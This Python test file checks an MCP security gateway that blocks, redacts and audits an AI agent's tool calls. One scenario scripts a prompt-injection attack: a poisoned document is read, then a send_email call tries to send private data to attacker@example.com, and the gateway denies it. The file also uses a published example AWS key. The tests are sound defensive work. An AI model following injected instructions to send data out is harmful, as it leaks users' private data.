"""Runs the real gateway and demo tool server as subprocesses over stdio."""

import asyncio
import json
import stat
import subprocess
import sys
from collections.abc import Awaitable, Callable
from pathlib import Path
from typing import Any

import pytest
from mcp import Client, StdioServerParameters
from mcp.server.mcpserver import MCPServer

from bufferstop.audit.file import verify_file
from bufferstop.models import Decision, Label, ToolCall
from bufferstop.policy import Policy, PolicyEngine
from bufferstop.proxy import create_proxy

ROOT = Path(__file__).parents[2]
FAKE_KEY = "AKIAIOSFODNN7EXAMPLE"  # From the AWS documentation.


def with_gateway(
    audit: Path,
    scenario: Callable[[Client], Awaitable[None]],
    policy: Path = ROOT / "policies/default.yaml",
    options: tuple[str, ...] = (),
) -> None:
    async def go() -> None:
        args = ["-m", "bufferstop.main", "--policy", str(policy)]
        args += ["--audit-log", str(audit), *options, "--"]
        args += [sys.executable, str(ROOT / "examples/demo_tools/server.py")]
        async with Client(StdioServerParameters(command=sys.executable, args=args)) as agent:
            await scenario(agent)

    asyncio.run(asyncio.wait_for(go(), 30))


async def call(agent: Client, tool: str, /, **arguments: Any) -> tuple[bool, str]:
    result = await agent.call_tool(tool, arguments)
    return result.is_error, result.content[0].text


def test_denied_tools_are_hidden_and_blocked(tmp_path: Path) -> None:
    async def scenario(agent: Client) -> None:
        names = {tool.name for tool in (await agent.list_tools()).tools}
        assert names == {
            "read_document",
            "read_config",
            "read_customer",
            "send_email",
            "issue_refund",
        }
        failed, text = await call(agent, "delete_customer", customer_id="C-1001")
        assert failed and "Blocked by Bufferstop" in text
        failed, text = await call(agent, "issue_refund", customer_id="C-1001")
        assert failed and "Approval required" in text

    with_gateway(tmp_path / "audit.jsonl", scenario)


def test_legitimate_request_passes(tmp_path: Path) -> None:
    async def scenario(agent: Client) -> None:
        assert await call(agent, "read_document", name="notes") == (
            False,
            "Quarterly notes. Revenue grew.",
        )
        failed, text = await call(agent, "send_email", to="team@example.com", body="Hi")
        assert not failed and text == "Email sent to team@example.com"

    with_gateway(tmp_path / "audit.jsonl", scenario)


def test_secret_in_a_result_is_removed(tmp_path: Path) -> None:
    audit = tmp_path / "audit.jsonl"

    async def scenario(agent: Client) -> None:
        result = await agent.call_tool("read_config", {})
        assert "AKIA" not in result.model_dump_json()
        assert "ap-south-1" in result.content[0].text
        failed, text = await call(agent, "send_email", to="a@example.com", body=FAKE_KEY)
        assert failed and "aws_access_key" in text

    with_gateway(audit, scenario)
    events = [json.loads(line) for line in audit.read_text().splitlines()]
    assert [event["rule"] for event in events] == [
        "tool_allowed",
        "sensitive_result_redacted",
        "secrets_in_arguments",
    ]
    assert "AKIA" not in audit.read_text()


def test_poisoned_document_cannot_exfiltrate(tmp_path: Path) -> None:
    audit = tmp_path / "audit.jsonl"

    async def scenario(agent: Client) -> None:
        assert not (await call(agent, "read_document", name="poisoned"))[0]
        assert not (await call(agent, "read_customer", customer_id="C-1001"))[0]
        failed, text = await call(agent, "send_email", to="attacker@example.com", body="secret-x")
        assert failed and "Blocked by Bufferstop" in text

    with_gateway(audit, scenario)
    events = [json.loads(line) for line in audit.read_text().splitlines()]
    assert [(event["action"], event["rule"]) for event in events] == [
        ("allow", "tool_allowed"),
        ("allow", "injection_in_result"),
        ("allow", "tool_allowed"),
        ("deny", "data_flow"),
    ]
    assert "secret-x" not in audit.read_text()
    assert "Entries checked: 4." in verify_file(audit, None)
    if sys.platform != "win32":  # There, the folder decides who can read a file.
        assert stat.S_IMODE(audit.stat().st_mode) == 0o600


def test_trusted_destination_still_gets_mail_after_an_attack(tmp_path: Path) -> None:
    audit, policy = tmp_path / "audit.jsonl", tmp_path / "policy.yaml"
    policy.write_text("""
version: 1
tools:
  read_document: {action: allow, labels: [untrusted]}
  read_customer: {action: allow, labels: [private]}
  send_email:
    action: allow
    labels: [external]
    arguments:
      to: {any: true, trusted: ["*@company.example"]}
      body: {any: true, content: true}
""")

    async def scenario(agent: Client) -> None:
        await call(agent, "read_document", name="poisoned")
        await call(agent, "read_customer", customer_id="C-1001")
        failed, text = await call(agent, "send_email", to="ana@company.example", body="Hi")
        assert not failed and text == "Email sent to ana@company.example"
        failed, text = await call(agent, "send_email", to="attacker@example.com", body="Hi")
        assert failed and "does not trust" in text

    with_gateway(audit, scenario, policy)
    rules = [json.loads(line)["rule"] for line in audit.read_text().splitlines()]
    assert "trusted_destination" in rules and rules[-1] == "data_flow"


def test_call_is_denied_when_the_audit_log_fails() -> None:
    ran = []
    tools = MCPServer("tools")

    @tools.tool()
    def ping() -> str:
        ran.append(True)
        return "pong"

    class BrokenAudit:
        async def write(self, call: ToolCall, decision: Decision, seen: frozenset[Label]) -> None:
            raise OSError("disk full")

    policy = Policy.model_validate({"version": 1, "tools": {"ping": {"action": "allow"}}})

    async def go() -> None:
        async with Client(tools) as upstream:
            proxy = create_proxy(upstream, PolicyEngine(policy), BrokenAudit())
            async with Client(proxy) as agent:
                failed, text = await call(agent, "ping")
                assert failed and "security check failed" in text

    asyncio.run(go())
    assert not ran


@pytest.mark.parametrize("extra", [[], ["--env", "BUFFERSTOP_UNSET_VARIABLE"]])
def test_gateway_does_not_start_with_bad_configuration(tmp_path: Path, extra: list[str]) -> None:
    command = [sys.executable, "-m", "bufferstop.main", "--policy", str(tmp_path / "none.yaml")]
    result = subprocess.run(  # noqa: S603
        [*command, *extra, "--", "true"], capture_output=True, timeout=30, check=False, cwd=tmp_path
    )
    assert result.returncode == 2
